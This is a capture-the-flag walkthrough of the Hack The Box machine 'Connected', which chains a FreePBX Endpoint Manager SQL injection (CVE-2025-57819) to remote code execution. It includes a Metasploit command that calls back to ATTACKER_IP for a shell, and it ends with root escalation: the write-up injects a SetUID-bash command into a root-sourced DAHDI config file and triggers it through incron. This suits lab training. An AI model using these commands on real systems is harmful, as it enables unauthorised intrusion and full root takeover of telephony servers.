# [Connected](https://app.hackthebox.com/machines/Connected)

`Connected` is an easy-difficulty Linux machine built around a `FreePBX`-based `VoIP` administration portal. Fingerprinting the exposed `FreePBX` version reveals that the instance is vulnerable to `CVE-2025-57819`, an unauthenticated `SQL` Injection in the Endpoint Manager module that can be exploited to plant a rogue administrator account. The instance is also vulnerable to `CVE-2025-61678`, an authenticated arbitrary file upload flaw in the same module through which a `PHP` webshell is uploaded using the rogue account. Both flaws are chained together, and command execution is obtained as the `asterisk` service account, providing a foothold on the box. For privilege escalation, enumeration reveals a dangerous incron configuration that can be abused. A system-wide watch triggers a helper script that runs as `root` whenever a specific spool file is written to. That helper reinitialises the `DAHDI` telephony service using a configuration file that is editable by the `asterisk` user. A reverse shell payload is injected into that configuration file, and the watched event is triggered, resulting in a shell as `root`.

## How many TCP ports are open on Connected?

1. Run a full TCP port scan with service and script detection. `-p-` scans all 65535 ports, `-sV` fingerprints the service version, and `-sC` runs the default NSE scripts.

```bash
nmap -sVC -p- connected.htb
```

**Results:**

```
PORT    STATE SERVICE   VERSION
22/tcp  open  ssh       OpenSSH 7.4 (protocol 2.0)
| ssh-hostkey:
|   2048 4e:60:38:6f:e7:78:6c:ca:58:62:a1:f1:56:ae:8d:30 (RSA)
|   256 12:41:55:26:9d:ad:3d:e8:bf:4e:31:aa:d7:d1:a5:d2 (ECDSA)
|_  256 8e:b6:96:e0:21:83:5d:1d:ce:8d:e2:6a:dd:38:c6:75 (ED25519)
80/tcp  open  http      Apache httpd 2.4.6 ((CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16)
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-title: Did not follow redirect to /admin
| http-robots.txt: 1 disallowed entry
|_/
443/tcp open  ssl/https Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
|_http-title: 400 Bad Request
|_ssl-date: TLS randomness does not represent time
| ssl-cert: Subject: commonName=pbxconnect/organizationName=SomeOrganization/stateOrProvinceName=SomeState/countryName=--
| Not valid before: 2025-11-30T14:07:27
|_Not valid after:  2026-11-30T14:07:27
|_http-server-header: Apache/2.4.6 (CentOS) OpenSSL/1.0.2k-fips PHP/7.4.16
```

**Answer:** `3`

---

## What domain does the FreePBX web server redirect to?

1. Request the site by IP and read the `Location` header of the redirect. That header names the virtual host the server expects, which is why the hosts entry above is needed.

**Answer:** `connected.htb`

---

## What FreePBX version is disclosed in the page footer?

1. Browse to `http://connected.htb/admin/config.php` and view the page source. FreePBX prints its exact version in the footer text of the login page.

```html
<div class="col-md-4" id="footer_text">
  <a href="http://www.freepbx.org" target="_blank">FreePBX</a> is a registered
  trademark of<br /><a
    href="http://www.freepbx.org/copyright.html"
    target="_blank"
  >
    Sangoma Technologies Inc.</a
  ><br />FreePBX 16.0.40.7 is licensed under the
  <a href="http://www.gnu.org/copyleft/gpl.html" target="_blank"> GPL</a
  ><br /><a href="http://www.freepbx.org/copyright.html" target="_blank"
    >Copyright&copy; 2007-2026</a
  >
</div>
<div class="col-md-4"></div>
```

**Answer:** `16.0.40.7`

---

## What CVE identifier corresponds to the unauthenticated SQL injection in the Endpoint Manager module that lets you create a rogue admin account on FreePBX version in use?

1. Search for public advisories against the FreePBX 16 branch. The Endpoint Manager SQL injection affects 15.x below 15.0.66, 16.x below 16.0.89 and 17.x below 17.0.3. Version 16.0.40.7 is in range.

The injectable parameter is `brand` on `/admin/ajax.php` with `module=FreePBX\modules\endpoint\ajax&command=model`. The endpoint is reachable without authentication and accepts stacked queries, so a `;` lets you append any SQL statement, such as an `INSERT` into the users table or into `cron_jobs`.

**Answer:** `CVE-2025-57819`

---

## What CVE identifier corresponds to the authenticated arbitrary file upload used to plant the webshell on FreePBX version in use?

1. The same Endpoint Manager module has an authenticated file upload flaw. The official path logs in with the rogue admin from the SQL injection and uploads a PHP webshell through it. This writeup does not need it, but it is the answer to the question.

**Answer:** `CVE-2025-61678`

---

## What user do you obtain a shell as after exploiting the chained vulnerabilities?

1. Run the Metasploit module for CVE-2025-57819. It uses the SQL injection to insert a row into the `cron_jobs` table. FreePBX's scheduler reads that table every minute and runs each enabled job as the `asterisk` service account, so the injected command runs within about 60 seconds. The module deletes its cron row after the session opens.

```bash
msfconsole -q -x "use exploit/unix/http/freepbx_unauth_sqli_to_rce; set RHOSTS connected.htb; set VHOST connected.htb; set LHOST ATTACKER_IP; run"
```

2. Drop from Meterpreter into a system shell and check who you are.

```bash
shell
whoami
```

**Answer:** `asterisk`

---

## Submit the flag located in the asterisk user's home directory.

1. Read the user flag from the `asterisk` home directory.

```bash
cat user.txt
```

<img width="557" height="248" alt="SCREEN01" src="https://github.com/user-attachments/assets/d3e3a26a-c837-44e7-a542-2d79f0e6eff8" />

---

## Which Linux daemon, similar to cron but driven by filesystem events instead of a schedule, is configured on this box?

1. List processes running as root, filtering out kernel threads. Any daemon that is not standard for a FreePBX host is worth looking up.

```bash
ps auxww | grep -v '\[' | grep root
```

**Results:**

```
root        752  0.0  0.0  15044  2856 ?        Ss   12:54   0:00 /usr/sbin/incrond
```

`incrond` is the incron daemon. It uses the kernel's inotify API to watch files and runs a command when a given event happens on them. Rules in `/etc/incron.d/` are system tables and their commands run as root.

**Answer:** `incron`

---

## Which spool file triggers an incron event that executes a root-owned helper script when the file is modified?

1. List the system incron tables, then read them. Each line has the form `<watched path> <event mask> <command>`.

```bash
ls -la /etc/incron.d
cat /etc/incron.d/legacy
```

**Results:**

```
/var/spool/asterisk/sysadmin/vpnget IN_CLOSE_WRITE /usr/sbin/sysadmin_openvpn -d
/var/spool/asterisk/sysadmin/intrusion_detection_stop IN_CLOSE_WRITE /etc/init.d/fail2ban stop
/var/spool/asterisk/sysadmin/update_system_cron IN_CLOSE_WRITE /usr/sbin/sysadmin_update_set_cron
/var/spool/asterisk/sysadmin/portmgmt_setup IN_CLOSE_WRITE /usr/sbin/sysadmin_portmgmt
/var/spool/asterisk/sysadmin/wanrouter_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_wanrouter_restart
/var/spool/asterisk/sysadmin/dahdi_restart IN_CLOSE_WRITE /usr/sbin/sysadmin_dahdi_restart
/usr/local/asterisk/ha_trigger IN_CLOSE_WRITE /usr/sbin/sysadmin_ha
```

The `dahdi_restart` rule runs `/usr/sbin/sysadmin_dahdi_restart` as root whenever the spool file is closed after a write. Any write is enough, for example `echo 1 >` or `touch`.

**Answer:** `/var/spool/asterisk/sysadmin/dahdi_restart`

---

## Which configuration file, writable by the asterisk user, gets sourced as a shell script when the DAHDI service restarts?

1. Read the root helper to see what it runs.

```bash
cat /usr/sbin/sysadmin_dahdi_restart
```

**Results:**

```sh
#!/bin/sh

/etc/init.d/asterisk stop

sleep 5

/etc/init.d/dahdi restart

sleep 5

export PATH=$PATH:/usr/local/sbin/:/usr/local/bin/
`which amportal` start
```

The helper restarts DAHDI through `/etc/init.d/dahdi`.

2. Find which files that init script sources. A sourced file runs as shell code inside the script, so anything written to it runs as root.

```bash
grep -n '\. /' /etc/init.d/dahdi
```

**Results:**

```
69:[ -r /etc/dahdi/init.conf ] && . /etc/dahdi/init.conf
```

3. Check ownership of the sourced config and of the spool directory that holds the trigger file.

```bash
ls -la /etc/dahdi/init.conf /var/spool/asterisk/sysadmin/
```

**Results:**

```
-rw-r--r--. 1 asterisk asterisk  771 Jun  5  2023 /etc/dahdi/init.conf

/var/spool/asterisk/sysadmin/:
total 4
drwxrwxr-x.  2 asterisk asterisk 4096 Nov 30  2025 .
drwxrwxr-x. 17 asterisk asterisk  234 Nov 26  2025 ..
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 amportal_restart
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 dahdi_restart
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 dns
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 email_setup
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 epm
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 ftp_setup
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 hostname_setup
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 incron_restart
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 intrusion_detection
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 intrusion_detection_banned
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 intrusion_detection_start
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 intrusion_detection_stop
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 mdadm
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 network
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 phone_configs
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 portmgmt_setup
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 poweroff
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 reboot
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 restapps_restart
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 restart_httpd
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 restart_queuecallback
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 restart_xmpp
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 tz
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 update_sysadmin_rpm
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 update_system
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 update_system_cron
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 ups_setup
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 vpnget
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 vpnstart
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 vpnstop
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 wanrouter_restart
-rw-rw-r--.  1 asterisk asterisk    0 Sep  8  2021 xmpppresence_restart
```

Both `init.conf` and `dahdi_restart` belong to `asterisk`. The full chain is:

```
write /var/spool/asterisk/sysadmin/dahdi_restart        (asterisk can write)
  -> incrond (root) sees IN_CLOSE_WRITE
    -> /usr/sbin/sysadmin_dahdi_restart                 (root)
      -> /etc/init.d/dahdi restart                      (root)
        -> . /etc/dahdi/init.conf                       (owned by asterisk, injectable)
```

**Answer:** `/etc/dahdi/init.conf`

---

## Submit the flag located in the root user's home directory.

1. Append a command to `init.conf` that leaves a SetUID root copy of bash on disk.

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash' >> /etc/dahdi/init.conf
```

2. Trigger the incron rule by writing to the watched spool file, then wait for the helper to stop Asterisk, sleep, and restart DAHDI.

```bash
echo 1 > /var/spool/asterisk/sysadmin/dahdi_restart
```

3. Run it with `-p` so bash keeps the effective UID of root instead of dropping it, and read the flag.

```bash
/tmp/rootbash -p -c 'cat /root/root.txt'
```

<img width="606" height="53" alt="SCREEN02" src="https://github.com/user-attachments/assets/09acbf60-cdac-4885-b797-fed182f5d451" />
